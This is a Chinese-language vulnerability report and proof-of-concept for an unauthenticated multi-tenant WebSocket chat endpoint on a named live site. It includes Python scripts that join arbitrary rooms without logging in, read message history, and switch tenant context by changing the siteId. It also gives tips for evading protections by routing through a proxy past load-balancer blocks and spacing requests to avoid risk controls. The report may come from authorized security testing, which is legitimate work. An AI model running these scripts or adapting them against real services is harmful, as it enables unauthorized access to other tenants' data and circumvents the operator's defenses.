# 多租户实时通道未认证接入 + 客户端 siteId 决定租户上下文

## 协议要点（从抓包/前端 bundle 得到，无需逆向私有加密）
- 端点：`wss://<host>/stream/ws/v1/handshake?clientType=web&siteId=<siteId>`
- 文本帧 JSON：`{"msgId":<int>,"msgData":{...}}`
  - `10001` 首帧登录：`{"token":"<会员token>","body":"<member/jwt 下发的 JWT>"}`（认证只在这里）
  - `10002` 进房/建房：`{"rid":"<房间号>"}`，服务端按 `<siteId>_<rid>` 建房
  - `10008` 进房推送
  - `10011` 历史消息：`{"rid","pageNum","pageSize","category":1,"categoryType":1,"beginTime","endTime"}`
- 响应里带 `esIndexName`，形如 `chat_msg_<siteId>_<yyyy_MM>`，直接暴露后端租户上下文。

## 匿名段脚本（拿 101 + 建房 + 读历史）

```python
#!/usr/bin/env python3
# pip install websocket-client
import json, time, websocket

HOST  = "www.gd2bet1-vip1321.com"   # 换成授权主机
SITE  = "9037"                      # 握手 siteId -> 后端租户上下文
RID   = "5833567"                   # 任意房间号
PROXY_HOST, PROXY_PORT = "127.0.0.1", 8788   # 平台出口；直连常被 ALB 403

URL = f"wss://{HOST}/stream/ws/v1/handshake?clientType=web&siteId={SITE}"

ws = websocket.create_connection(
    URL, timeout=10,
    http_proxy_host=PROXY_HOST, http_proxy_port=PROXY_PORT, proxy_type="http")
print("[+] handshake OK (101), 无 Cookie/无 token/无 Origin 亦可")

def recv(n=3, t=3.0):
    out = []
    ws.settimeout(t)
    for _ in range(n):
        try:
            out.append(ws.recv())
        except Exception:
            break
        time.sleep(3)          # 串行 >=3s，避免风控
    return out

# 1) 未登录直接进房：服务端自动创建 <siteId>_<rid>
ws.send(json.dumps({"msgId": 10002, "msgData": {"rid": RID}}))
resp = recv()
print("[joinRoom]", resp)
# 期望: status_code=6000 message=成功 data.roomStatus=1, esIndexName=chat_msg_9037_YYYY_MM

# 2) 未登录读该房间历史（空房时 total=1, list=null）
ws.send(json.dumps({"msgId": 10011, "msgData": {
    "rid": RID, "pageNum": 1, "pageSize": 20,
    "category": 1, "categoryType": 1,
    "beginTime": "2024-03-01 00:00:00", "endTime": "2026-12-31 23:00:00"}}))
print("[history]", recv())
ws.close()
```

## 租户解绑验证（可选，需合法会员 token + JWT）

```python
# 先匿名段不变；改为带凭据首帧，且握手 siteId 与 token 所属租户不一致
ws2 = websocket.create_connection(
    f"wss://{HOST}/stream/ws/v1/handshake?clientType=web&siteId=1000",
    timeout=10, http_proxy_host=PROXY_HOST, http_proxy_port=PROXY_PORT,
    proxy_type="http")
ws2.send(json.dumps({"msgId": 10001, "msgData": {
    "token": "<9037 会员 token>", "body": "<member/jwt 下发的 JWT>"}}))
time.sleep(3)
print("[10001]", ws2.recv())
# 成立: status_code=6000 且 esIndexName=chat_msg_1000_YYYY_MM（token 属 9037）
# 同一 token 走 REST 换 X-API-SITE 会返回 6001，形成对照
```

## 判据
| 现象 | 含义 |
|---|---|
| 无 Cookie/无 token 建连 → 101 | 仅说明握手不鉴权 |
| 匿名 `10002` → `6000` + `esIndexName=chat_msg_<客户端siteId>_...` | 漏洞成立（任意建房 + 租户由客户端决定） |
| 匿名 `10011` → `6000` | 历史接口同样未认证（注意空房 total=1/list=null 不算泄露） |
| 首帧空/随机 token 或 token 与 JWT 错配 → `6032 token不可用` | 反证：认证只在首帧，不是完全无鉴权 |
| 首帧 `10001` 换 siteId 仍 `6000` | 实时层租户与身份解绑（跨租户上下文切换） |
| 发言被 `6033` 等级门禁拦截 | 影响面收窄，通常只能到 low/medium |

## 失败排查
- HTTP 403 / 连接被拒：直连 IP 被 ALB 拦，必须走平台代理出口（CONNECT）。
- 一律 6032：首帧不是 10001，或 token 与 JWT 不是同一账号签发；先各自单独确认可用再组合。
- 10002 返回非 6000：rid 非法/被封禁，换纯数字房号。
- 历史读不到别人消息：正常，服务端按身份过滤；不要据此否定握手/建房层的未认证结论。
